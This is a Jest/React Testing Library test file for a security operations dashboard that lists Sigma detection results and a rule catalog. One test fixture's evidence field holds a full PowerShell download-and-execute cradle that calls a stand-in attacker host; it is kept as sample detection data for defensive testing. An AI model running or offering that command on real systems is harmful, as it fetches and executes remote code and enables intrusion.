import React from "react"
import { render, screen, waitFor, within } from "@testing-library/react"
import userEvent from "@testing-library/user-event"
import {
  DETECTION_RESULTS_ENDPOINT,
  SIGMA_RULES_ENDPOINT,
  SIGMA_STATUS_ENDPOINT,
  buildDetectionResultsQueryString,
  buildSigmaCatalogQueryString,
  fetchDetectionResultById,
  fetchSigmaEngineStatus,
  fetchSigmaRules,
  normalizeSigmaRuleCatalogItem,
  queryDetectionResults,
} from "@/lib/api"
import { DetectionDashboard, DetectionResultDetailPanel } from "@/features/detections"
import type {
  DetectionResult,
  DetectionResultListResponse,
  SigmaEngineStatusResponse,
  SigmaRuleCatalogListResponse,
} from "@/types"

function mockFetchJson(body: unknown, status = 200, headers: Record<string, string> = {}): Response {
  return {
    ok: status >= 200 && status < 300,
    status,
    headers: {
      get: (name: string) => {
        const lower = name.toLowerCase()
        if (lower === "content-type") return "application/json"
        return headers[lower] ?? headers[name] ?? null
      },
    },
    json: async () => body,
    text: async () => JSON.stringify(body),
  } as unknown as Response
}

function makeDetectionResultFixture(overrides: Partial<DetectionResult> = {}): DetectionResult {
  return {
    detection_id: "aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaaa",
    created_at: "2026-12-05T10:15:00Z",
    source_event_id: "bbbbbbbb-bbbb-4bbb-8bbb-bbbbbbbbbbbb",
    source_event_ref: {
      event_id: "bbbbbbbb-bbbb-4bbb-8bbb-bbbbbbbbbbbb",
      timestamp: "2026-12-05T10:14:58Z",
      host: "wks-fin-01",
      event_type: "process.create",
    },
    detector_type: "rule_sigma",
    detector_id: "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d3001",
    detector_version: "1.0.0",
    severity: 4,
    confidence: 1.0,
    matched_indicators: ["command_line=re:DownloadString"],
    evidence: [
      {
        field: "command_line",
        value: "powershell.exe -NoP -Command IEX (New-Object Net.WebClient).DownloadString('http://evil.invalid/p.ps1')",
        indicator: "DownloadString",
      },
    ],
    mitre_tactics: ["TA0002"],
    mitre_techniques: ["T1059.001"],
    explanation: "Sigma rule matched PowerShell web download cradle execution",
    explanation_data: {
      rule_title: "PowerShell Web Download Cradle and In-Memory Execution",
      matched_fields: ["image", "command_line"],
      indicator_count: 1,
    },
    rule_metadata: {
      rule_id: "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d3001",
      title: "PowerShell Web Download Cradle and In-Memory Execution",
      rule_version: "1.0.0",
      rule_hash: "sha256:1122334455667788",
      status: "experimental",
      level: "high",
      logsource: {
        category: "process_creation",
        product: "windows",
      },
      author: "Pranjal (AutoSOC)",
      tags: ["attack.execution", "attack.t1059.001"],
      target_event_types: ["process.create"],
      source_path: "/opt/autosoc/backend/app/detection/rules_sigma/win_powershell_download_cradle_execution.yml",
    },
    raw_score: null,
    feature_snapshot: {
      categorical: {
        event_type: "process.create",
        event_category: "process",
        source: "sysmon",
        severity: 4,
      },
      network: {
        is_external_to_internal: false,
      },
      process: {
        process_name: "powershell.exe",
        has_encoded_command: false,
        command_line_length: 98,
        is_lolbin: true,
      },
      file: {},
      dns: {},
      temporal: {
        hour_of_day: 10,
        day_of_week: 5,
        is_business_hours: true,
        // Deferred interval must be ignored cleanly by adapter
        time_since_last_event_from_host: 99,
      },
      // Deferred namespace must never render
      behavioral: { event_rate_5m: 12 },
    } as DetectionResult["feature_snapshot"],
    ...overrides,
  }
}

function makeSigmaStatusFixture(
  overrides: Partial<SigmaEngineStatusResponse> = {}
): SigmaEngineStatusResponse {
  return {
    configured: true,
    engine_available: false,
    catalog_available: true,
    runtime_enabled: false,
    status: "disabled",
    loaded_rules_count: 21,
    invalid_rules_count: 0,
    http_ingestion_hook_active: false,
    kafka_ingestion_hook_active: false,
    diagnostics: [],
    diagnostic_message:
      "Sigma runtime detection is disabled by default; read-only rule catalog is available.",
    checked_at: "2026-12-05T13:50:00Z",
    ...overrides,
  }
}

function makeSigmaCatalogFixture(
  overrides: Partial<SigmaRuleCatalogListResponse> = {}
): SigmaRuleCatalogListResponse {
  return {
    items: [
      {
        rule_id: "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d3001",
        title: "PowerShell Web Download Cradle and In-Memory Execution",
        description: "Detects PowerShell download-and-execute cradles.",
        author: "Pranjal (AutoSOC)",
        status: "experimental",
        level: "high",
        severity: 4,
        logsource: { category: "process_creation", product: "windows" },
        target_event_types: ["process.create"],
        mitre_tactics: ["TA0002"],
        mitre_techniques: ["T1059.001"],
        tags: ["attack.execution", "attack.t1059.001"],
        rule_version: "1.0.0",
        rule_hash: "sha256:1122334455667788",
      },
    ],
    count: 1,
    total: 21,
    limit: 20,
    offset: 0,
    has_more: true,
    runtime_enabled: false,
    engine_available: false,
    catalog_available: true,
    ...overrides,
  }
}

describe("Day 39 Central Integration — DetectionResult & Sigma Catalog API Clients", () => {
  const originalFetch = global.fetch

  afterEach(() => {
    global.fetch = originalFetch
    jest.restoreAllMocks()
  })

  it("serializes validated query strings and rejects contradictory severity bounds before HTTP calls", async () => {
    const qs = buildDetectionResultsQueryString({
      detector_type: "rule_sigma",
      detector_id: "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d3001",
      source_event_id: "BBBBBBBB-BBBB-4BBB-8BBB-BBBBBBBBBBBB",
      min_severity: 3,
      severity: 4,
      sort_by: "event_timestamp",
      sort_order: "asc",
      limit: 500,
      offset: -1,
    })
    const params = new URLSearchParams(qs)
    expect(params.get("detector_type")).toBe("rule_sigma")
    expect(params.get("detector_id")).toBe("6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d3001")
    expect(params.get("source_event_id")).toBe("bbbbbbbb-bbbb-4bbb-8bbb-bbbbbbbbbbbb")
    expect(params.get("min_severity")).toBe("3")
    expect(params.get("severity")).toBe("4")
    expect(params.get("sort_by")).toBe("event_timestamp")
    expect(params.get("sort_order")).toBe("asc")
    expect(params.get("limit")).toBe("100")
    expect(params.get("offset")).toBeNull()

    const fetchSpy = jest.fn()
    global.fetch = fetchSpy as unknown as typeof fetch

    await expect(
      queryDetectionResults({ min_severity: 5, severity: 3 })
    ).rejects.toThrow(/min_severity must be less than or equal to severity/i)
    expect(fetchSpy).not.toHaveBeenCalled()

    const sigmaQs = buildSigmaCatalogQueryString({
      level: "HIGH",
      product: "Windows",
      category: "Process_Creation",
      status: "experimental",
      service: "bad/service",
      limit: 20,
      offset: 20,
    })
    const sigmaParams = new URLSearchParams(sigmaQs)
    expect(sigmaParams.get("level")).toBe("high")
    expect(sigmaParams.get("product")).toBe("windows")
    expect(sigmaParams.get("category")).toBe("process_creation")
    expect(sigmaParams.get("status")).toBe("experimental")
    expect(sigmaParams.get("service")).toBeNull()
    expect(sigmaParams.get("offset")).toBe("20")
  })

  it("queries GET /api/v1/detections/results, detail, sigma catalog, and status cleanly while stripping source_path", async () => {
    const sampleResult = makeDetectionResultFixture()
    const listBody: DetectionResultListResponse = {
      items: [sampleResult],
      count: 1,
      total: 1,
      limit: 20,
      offset: 0,
      has_more: false,
    }
    const sigmaListWithLeak = {
      ...makeSigmaCatalogFixture(),
      items: [
        {
          ...makeSigmaCatalogFixture().items[0],
          source_path: "/secret/rules/win_ps.yml",
          raw_yaml: "title: secret",
        },
      ],
    }

    global.fetch = jest
      .fn()
      .mockResolvedValueOnce(mockFetchJson(listBody))
      .mockResolvedValueOnce(mockFetchJson(sampleResult))
      .mockResolvedValueOnce(mockFetchJson(sigmaListWithLeak))
      .mockResolvedValueOnce(mockFetchJson(makeSigmaStatusFixture())) as unknown as typeof fetch

    const resPage = await queryDetectionResults({ limit: 20, offset: 0 })
    expect(resPage.items).toHaveLength(1)
    expect(resPage.total).toBe(1)

    const detail = await fetchDetectionResultById(sampleResult.detection_id)
    expect(detail.detection_id).toBe(sampleResult.detection_id)
    expect("behavioral" in (detail.feature_snapshot ?? {})).toBe(false)

    const catalog = await fetchSigmaRules()
    expect(catalog.total).toBe(21)
    expect("source_path" in catalog.items[0]).toBe(false)
    expect("raw_yaml" in catalog.items[0]).toBe(false)

    const status = await fetchSigmaEngineStatus()
    expect(status.status).toBe("disabled")
    expect(status.runtime_enabled).toBe(false)
    expect(status.loaded_rules_count).toBe(21)

    expect(normalizeSigmaRuleCatalogItem({ title: "Missing rule_id" })).toBeNull()
  })
})

describe("Day 39 Central Integration — DetectionDashboard Tabbed Contract UI", () => {
  const originalFetch = global.fetch

  afterEach(() => {
    global.fetch = originalFetch
    jest.restoreAllMocks()
  })

  it("preserves legacy mount behavior, loads Per-Event Results + detail provenance/explanation separately, and loads Sigma catalog/status", async () => {
    const sampleResult = makeDetectionResultFixture()
    const observedUrls: string[] = []

    global.fetch = jest.fn(async (input: RequestInfo | URL) => {
      const url = String(input)
      observedUrls.push(url)

      if (url.includes(SIGMA_STATUS_ENDPOINT)) {
        return mockFetchJson(makeSigmaStatusFixture())
      }
      if (url.includes(SIGMA_RULES_ENDPOINT)) {
        const isPage2 = url.includes("offset=20")
        return mockFetchJson(
          makeSigmaCatalogFixture({
            offset: isPage2 ? 20 : 0,
            has_more: !isPage2,
            items: isPage2
              ? [
                  {
                    ...makeSigmaCatalogFixture().items[0],
                    rule_id: "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d3012",
                    title: "Rundll32 Proxy Export Handlers or Staging DLL Execution",
                  },
                ]
              : makeSigmaCatalogFixture().items,
          })
        )
      }
      if (url.includes(`${DETECTION_RESULTS_ENDPOINT}/${sampleResult.detection_id}`)) {
        return mockFetchJson(sampleResult)
      }
      if (url.includes(DETECTION_RESULTS_ENDPOINT)) {
        const isPage2 = url.includes("offset=20")
        return mockFetchJson({
          items: [sampleResult],
          count: 1,
          total: 25,
          limit: 20,
          offset: isPage2 ? 20 : 0,
          has_more: !isPage2,
        })
      }
      if (url.includes("/api/v1/detections/rules")) {
        return mockFetchJson({ items: [], count: 0 })
      }
      if (url.includes("/api/v1/detections")) {
        return mockFetchJson({
          items: [],
          count: 0,
          total: 0,
          limit: 20,
          offset: 0,
          has_more: false,
        })
      }
      return mockFetchJson({ detail: "Not found" }, 404)
    }) as unknown as typeof fetch

    const user = userEvent.setup()
    render(<DetectionDashboard />)

    // Legacy tab mounts first with zero unexpected Day 39 requests
    expect(await screen.findByText(/Deterministic Rule Registry/i)).toBeInTheDocument()
    expect(observedUrls.some((u) => u.includes(DETECTION_RESULTS_ENDPOINT))).toBe(false)
    expect(observedUrls.some((u) => u.includes(SIGMA_RULES_ENDPOINT))).toBe(false)

    // Switch to Per-Event Results tab
    await user.click(screen.getByRole("tab", { name: /Per-Event Results/i }))
    expect(await screen.findByText("wks-fin-01")).toBeInTheDocument()

    // Paginate to page 2 and inspect result detail
    await user.click(screen.getByRole("button", { name: "Next detection results page" }))
    await waitFor(() =>
      expect(observedUrls.some((u) => u.includes(`${DETECTION_RESULTS_ENDPOINT}?`) && u.includes("offset=20"))).toBe(
        true
      )
    )

    await user.click(
      screen.getByRole("button", { name: `Inspect detection result ${sampleResult.detection_id}` })
    )
    const detailCard = await screen.findByLabelText("Detection result detail view")
    const provenanceSection = await within(detailCard).findByLabelText("Rule catalog provenance")
    const explanationSection = within(detailCard).getByLabelText("Per-event match explanation")
    const snapshotSection = within(detailCard).getByLabelText("Approved feature snapshot")

    // Provenance & Explanation remain separate, source_path never appears, behavioral never appears
    expect(provenanceSection).toHaveTextContent("sha256:1122334455667788")
    expect(provenanceSection).not.toHaveTextContent("win_powershell_download_cradle_execution.yml")
    expect(provenanceSection).not.toHaveTextContent("matched_fields")
    expect(explanationSection).toHaveTextContent("image, command_line")
    expect(explanationSection).not.toHaveTextContent("sha256:1122334455667788")
    expect(snapshotSection).toHaveTextContent("powershell.exe")
    expect(snapshotSection).not.toHaveTextContent("behavioral")
    expect(snapshotSection).not.toHaveTextContent("time_since_last_event_from_host")

    // Switch to Sigma Rule Catalog & Status tab
    await user.click(screen.getByRole("tab", { name: /Sigma Rule Catalog/i }))
    const statusCard = await screen.findByLabelText("Sigma engine operational status")
    expect(statusCard).toHaveTextContent("Status: DISABLED")
    expect(statusCard).toHaveTextContent("Runtime Detection: Disabled (Default)")
    expect(statusCard).toHaveTextContent("Loaded Rules: 21")
    expect(statusCard).toHaveTextContent("HTTP Hook: Inactive")
    expect(statusCard).toHaveTextContent("Kafka Hook: Inactive")

    await user.click(screen.getByRole("button", { name: "Next Sigma catalog page" }))
    expect(
      await screen.findByText("Rundll32 Proxy Export Handlers or Staging DLL Execution")
    ).toBeInTheDocument()
  })

  it("renders partial/nullable DetectionResult fields and HTTP errors safely without mock fallback", async () => {
    const partialResult = makeDetectionResultFixture({
      rule_metadata: null,
      explanation: null,
      explanation_data: null,
      evidence: [],
      matched_indicators: [],
      feature_snapshot: null,
    })

    const { rerender } = render(
      <DetectionResultDetailPanel
        result={partialResult}
        isLoading={false}
        error={null}
        onBack={jest.fn()}
      />
    )

    expect(
      screen.getByText(/No rule catalog provenance metadata attached to this result/i)
    ).toBeInTheDocument()
    expect(
      screen.getByText(/No per-event explanation data was recorded for this detection result/i)
    ).toBeInTheDocument()
    expect(
      screen.getByText(/No approved deterministic feature snapshot groups available/i)
    ).toBeInTheDocument()

    rerender(
      <DetectionResultDetailPanel
        result={null}
        isLoading={false}
        error="Detection result not found (HTTP 404)."
        errorCorrelationId="corr-res-404"
        onBack={jest.fn()}
        onRetry={jest.fn()}
      />
    )
    const alert = screen.getByRole("alert")
    expect(alert).toHaveTextContent("Detection result not found (HTTP 404).")
    expect(alert).toHaveTextContent("corr-res-404")
  })
})
